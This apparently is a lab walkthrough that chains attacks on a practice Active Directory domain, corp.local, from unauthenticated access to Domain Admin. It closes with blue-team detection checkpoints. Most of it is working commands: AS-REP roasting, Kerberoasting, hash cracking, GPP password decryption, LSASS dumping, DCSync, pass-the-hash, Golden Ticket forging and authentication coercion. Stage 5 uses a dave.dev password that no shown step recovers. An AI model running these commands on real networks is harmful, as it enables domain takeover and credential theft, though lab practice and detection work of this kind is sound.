# Attack Path: from unauthenticated to Domain Admin

A full chained walkthrough of `corp.local`. Each stage lists the goal, the
commands (both Impacket-from-Linux and Rubeus/PowerView-from-Windows where it
makes sense), and what you've gained.

Assumed attacker position: network access to `10.10.10.0/24` and a knowledge of
the domain (or discovered via a null session / basic enum). Attacker host can be
a Kali box on the host-only network, or WS01 itself with the offensive tooling
dropped on it.

Tooling referenced: Impacket, Rubeus, PowerView, BloodHound/SharpHound, hashcat,
`gpp-decrypt`.

---

## Stage 0 — Enumeration

```bash
# Enumerate users without creds (RID cycling / null session where allowed)
nxc smb 10.10.10.10 -u '' -p '' --users
# or Kerberos user enum (no creds needed):
kerbrute userenum -d corp.local --dc 10.10.10.10 users.txt
```

Build a `users.txt` containing at least: `alice.hr`, `bob.it`, `dave.dev`,
`svc-sql`, `mgmt-svc`.

---

## Stage 1 — AS-REP Roasting (no credentials required)

**Goal:** get a crackable hash for `mgmt-svc` (pre-auth disabled).

```bash
# Impacket - ask for AS-REP for any user missing pre-auth
impacket-GetNPUsers corp.local/ -usersfile users.txt -no-pass -dc-ip 10.10.10.10 -format hashcat -outputfile asrep.hash
```

```powershell
# Rubeus from a Windows foothold
Rubeus.exe asreproast /user:mgmt-svc /format:hashcat /nowrap
```

Crack it:

```bash
hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt
# recovers: mgmt-svc : Autumn2023!
```

**Gained:** valid domain credentials for `mgmt-svc` — your first authenticated
user.

---

## Stage 2 — Kerberoasting (needs any domain user)

**Goal:** crack the `svc-sql` service account via its SPN. Now that you have
`mgmt-svc`, request the TGS.

```bash
impacket-GetUserSPNs corp.local/mgmt-svc:'Autumn2023!' -dc-ip 10.10.10.10 -request -outputfile kerb.hash
```

```powershell
Rubeus.exe kerberoast /user:svc-sql /format:hashcat /nowrap
```

Crack it:

```bash
hashcat -m 13100 kerb.hash /usr/share/wordlists/rockyou.txt
# recovers: svc-sql : Passw0rd123
```

**Gained:** `svc-sql` credentials. (In this lab svc-sql is not itself
privileged; the value is practising the technique and widening your set of
accounts. The real escalation runs through Stages 4–5.)

---

## Stage 3 — GPP cpassword from SYSVOL (parallel loot)

**Goal:** recover the `ladmin` local-admin password left in a GPP preference.
Any authenticated user can read SYSVOL.

```bash
# Pull GPP passwords over SMB
nxc smb 10.10.10.10 -u mgmt-svc -p 'Autumn2023!' -M gpp_password
# or manually:
smbclient //10.10.10.10/SYSVOL -U corp.local/mgmt-svc%'Autumn2023!' -c 'recurse ON; prompt OFF; mget *Groups.xml'
gpp-decrypt T7buX2g4k4hkVLB87PEmztB/yODw2uh2aLwN/rUwUtlTKYepMt3f64UAKHhqDagA
# -> SuperSecret2024!
```

**Gained:** `ladmin` / `SuperSecret2024!`. A local admin pushed by policy —
useful for lateral movement onto hosts that honor it. Keep it in your back
pocket; the primary chain continues through ACLs.

---

## Stage 4 — Find and abuse the weak ACL (BloodHound)

**Goal:** discover that `dave.dev` is over-privileged, and get control of
`dave.dev`.

First, collect with any authenticated user:

```bash
# SharpHound collection (run from Windows) or:
bloodhound-python -u mgmt-svc -p 'Autumn2023!' -d corp.local -ns 10.10.10.10 -c All
```

In BloodHound you'll see two dangerous edges from `dave.dev`:
- `GenericAll` → **Developers OU**
- `GetChanges` + `GetChangesAll` → **corp.local** (DCSync)

You still need `dave.dev` itself. Paths to it in this lab:
- **Via the Developers OU GenericAll is circular** (dave already owns it), so
  pivot through the host where dave logs on, **or**
- Use the `ladmin` local admin (Stage 3) to move laterally to WS01 where a
  `dave.dev` session/credential may be cached, then dump it:

```bash
# lateral move with the recovered local admin, then dump LSASS secrets
impacket-psexec 'ladmin:SuperSecret2024!@10.10.10.30'   # WS01
# on the host: dump cached creds
Invoke-Mimikatz -Command '"sekurlsa::logonpasswords"'   # or comsvcs.dll minidump + pypykatz
```

> In a clean build, seed a `dave.dev` interactive logon on WS01 (or just
> authenticate once as dave) so this cache exists. If you prefer a direct path,
> grant the GenericAll to a group `alice.hr` can reach instead — the technique
> is identical.

Once you control `dave.dev`:

**Gained:** `dave.dev`, which holds domain-root replication rights.

---

## Stage 5 — DCSync → Domain Admin

**Goal:** use `dave.dev`'s replication rights to pull every secret in the
domain, including `krbtgt` and `Administrator`.

```bash
impacket-secretsdump 'corp.local/dave.dev:Spring2024!@10.10.10.10' -just-dc
# dumps NTDS: Administrator NTLM, krbtgt NTLM, all user hashes
```

```powershell
# Mimikatz equivalent
lsadump::dcsync /domain:corp.local /user:krbtgt
lsadump::dcsync /domain:corp.local /user:Administrator
```

**Gained:**
- **Administrator NTLM hash** → pass-the-hash to the DC:
  ```bash
  impacket-psexec -hashes :<admin_nt_hash> corp.local/Administrator@10.10.10.10
  ```
- **krbtgt hash** → forge a Golden Ticket for persistence:
  ```powershell
  kerberos::golden /user:Administrator /domain:corp.local /sid:<domain-SID> /krbtgt:<krbtgt_nt_hash> /ptt
  ```

**You are now Domain Admin.**

---

## Optional Stage — Unconstrained Delegation (alternative DA path)

This lab also flags **SRV01** for unconstrained delegation, which is a second,
independent road to DA — good for practising delegation abuse specifically.

**Goal:** capture a privileged TGT cached on SRV01.

1. Get control of SRV01 (e.g. via one of the accounts above with local admin on
   it, or lateral movement). Start monitoring for TGTs:
   ```powershell
   Rubeus.exe monitor /interval:5 /nowrap
   ```
2. **Coerce** the DC's machine account to authenticate to SRV01 using the
   printer bug or PetitPotam:
   ```bash
   # from attacker, force DC01$ to auth to SRV01 (10.10.10.20)
   printerbug.py 'corp.local/mgmt-svc:Autumn2023!'@10.10.10.10 10.10.10.20
   # or: PetitPotam.py -u mgmt-svc -p 'Autumn2023!' 10.10.10.20 10.10.10.10
   ```
3. Rubeus captures the `DC01$` TGT. A domain controller's machine account can
   DCSync, so:
   ```powershell
   Rubeus.exe ptt /ticket:<base64 DC01$ TGT>
   # then DCSync as DC01$
   lsadump::dcsync /user:krbtgt
   ```

Same destination (`krbtgt` / full compromise), different technique — exercises
delegation + coercion rather than ACLs.

---

## Detection checkpoints (blue-team practice)

Re-run each stage with Windows Security auditing turned up and watch for:
- Stage 1: **4768** AS-REQ, Pre-Auth type 0
- Stage 2: **4769** TGS, encryption type `0x17` (RC4), burst volume
- Stage 3: **4663** reads on SYSVOL `Groups.xml`
- Stage 4/5: **4662** with replication GUIDs `1131f6aa…` / `1131f6ad…`
- Delegation stage: coercion RPC calls (MS-RPRN `RpcRemoteFindFirstPrinterChangeNotification`, EFSRPC), and 4769 for the coerced machine account to SRV01.
